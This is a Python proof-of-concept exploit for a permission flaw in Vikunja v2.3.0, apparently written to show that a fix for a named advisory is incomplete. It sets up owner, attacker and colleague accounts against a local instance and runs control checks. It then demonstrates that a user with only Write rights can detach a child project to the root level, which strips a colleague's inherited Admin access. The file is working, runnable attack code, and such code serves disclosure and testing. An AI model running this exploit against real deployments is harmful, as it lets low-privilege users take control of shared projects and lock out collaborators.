#!/usr/bin/env python3
"""Vikunja v2.3.0: incomplete fix for GHSA-2vq4-854f-5c72 (reparent gate skips detach-to-root).
Usage: python3 -I proof.py http://127.0.0.1:3456"""
import json, sys, random, time, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"

def req(method, path, tok=None, body=None):
    for i in range(12):
        s, b = _req(method, path, tok, body)
        if s != 429:
            return s, b
        time.sleep(10)
    return s, b

def _req(method, path, tok=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    h = {"Content-Type": "application/json"}
    if tok:
        h["Authorization"] = "Bearer " + tok
    r = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=30) as x:
            raw = x.read()
            return x.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")[:300]

def fail(msg):
    print("FAIL:", msg)
    print("PROOF: FAILED")
    sys.exit(1)

def main():
    sfx = "%08d" % random.randint(0, 10**8)
    pw = "Passw0rd!" + sfx
    tok, names = {}, {}
    for role in ("owner", "attacker", "colleague"):
        u = role + sfx
        names[role] = u
        s, b = req("POST", "/register", body={"username": u, "password": pw, "email": u + "@example.com"})
        if s != 200:
            fail("register %s: %s %s" % (u, s, b))
        s, b = req("POST", "/login", body={"username": u, "password": pw})
        if s != 200:
            fail("login %s: %s %s" % (u, s, b))
        tok[role] = b["token"]

    # owner builds Parent -> Child
    s, P = req("PUT", "/projects", tok["owner"], {"title": "Parent"})
    if s != 201: fail("create parent %s %s" % (s, P))
    s, C = req("PUT", "/projects", tok["owner"], {"title": "Child", "parent_project_id": P["id"]})
    if s != 201 or C.get("parent_project_id") != P["id"]: fail("create child %s %s" % (s, C))
    # owner shares Parent: attacker = Write (1), colleague = Admin (2)
    s, b = req("PUT", "/projects/%d/users" % P["id"], tok["owner"], {"username": names["attacker"], "permission": 1})
    if s != 201: fail("share attacker %s %s" % (s, b))
    s, b = req("PUT", "/projects/%d/users" % P["id"], tok["owner"], {"username": names["colleague"], "permission": 2})
    if s != 201: fail("share colleague %s %s" % (s, b))
    s, A = req("PUT", "/projects", tok["attacker"], {"title": "Attacker root"})
    if s != 201: fail("attacker root %s %s" % (s, A))

    print("[setup] parent=%d child=%d attacker_root=%d" % (P["id"], C["id"], A["id"]))

    # Preconditions
    s, b = req("GET", "/projects/%d" % C["id"], tok["colleague"])
    if s != 200: fail("colleague should read child before attack, got %s" % s)
    print("[pre] colleague (Admin on parent) GET child -> %d" % s)
    r = urllib.request.Request(BASE + "/projects/%d" % C["id"], headers={"Authorization": "Bearer " + tok["attacker"]})
    with urllib.request.urlopen(r, timeout=30) as x:
        mp = x.headers.get("x-max-permission")
    if mp != "1":
        fail("attacker should have inherited Write(1) on child, got %s" % mp)
    print("[pre] attacker max_permission on child = 1 (Write, inherited)")

    # Controls: the permission rules hold on the guarded paths
    s, b = req("DELETE", "/projects/%d/users/%s" % (P["id"], names["colleague"]), tok["attacker"])
    print("[control] attacker removes colleague's share -> %s" % s)
    if s != 403: fail("control: Write user could remove a share (%s)" % s)
    s, b = req("DELETE", "/projects/%d" % C["id"], tok["attacker"])
    print("[control] attacker deletes child -> %s" % s)
    if s != 403: fail("control: Write user could delete child (%s)" % s)
    s, b = req("POST", "/projects/%d" % C["id"], tok["attacker"], {"title": "Child", "parent_project_id": A["id"]})
    print("[control] attacker reparents child under own root (fixed path) -> %s" % s)
    if s != 403: fail("control: reparent to non-zero parent not blocked (%s)" % s)
    s, b = req("GET", "/projects/%d" % C["id"], tok["owner"])
    if s != 200 or b.get("parent_project_id") != P["id"]: fail("child moved by control step?")

    # Gap: reparent to root (parent_project_id = 0) is not gated
    s, b = req("POST", "/projects/%d" % C["id"], tok["attacker"], {"title": "Child", "parent_project_id": 0})
    print("[gap] attacker detaches child to root (parent_project_id=0) -> %s" % s)
    if s != 200: fail("detach rejected (%s %s)" % (s, b))
    s, b = req("GET", "/projects/%d" % C["id"], tok["owner"])
    if s != 200 or b.get("parent_project_id") != 0: fail("child not detached: %s %s" % (s, b))
    print("[gap] child parent_project_id is now %s (was %d)" % (b.get("parent_project_id"), P["id"]))
    s, b = req("GET", "/projects/%d" % C["id"], tok["colleague"])
    print("[gap] colleague (still Admin on parent) GET child -> %s" % s)
    if s != 403: fail("colleague still has access (%s)" % s)
    s, b = req("GET", "/projects/%d/users" % P["id"], tok["owner"])
    still = s == 200 and any(x.get("username") == names["colleague"] and x.get("permission") == 2 for x in b)
    if not still: fail("colleague share unexpectedly changed")
    print("[gap] colleague's Admin share on parent still exists, but access to child is gone")
    print("PROOF: OK")
    sys.exit(0)

if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        fail("exception: %r" % e)
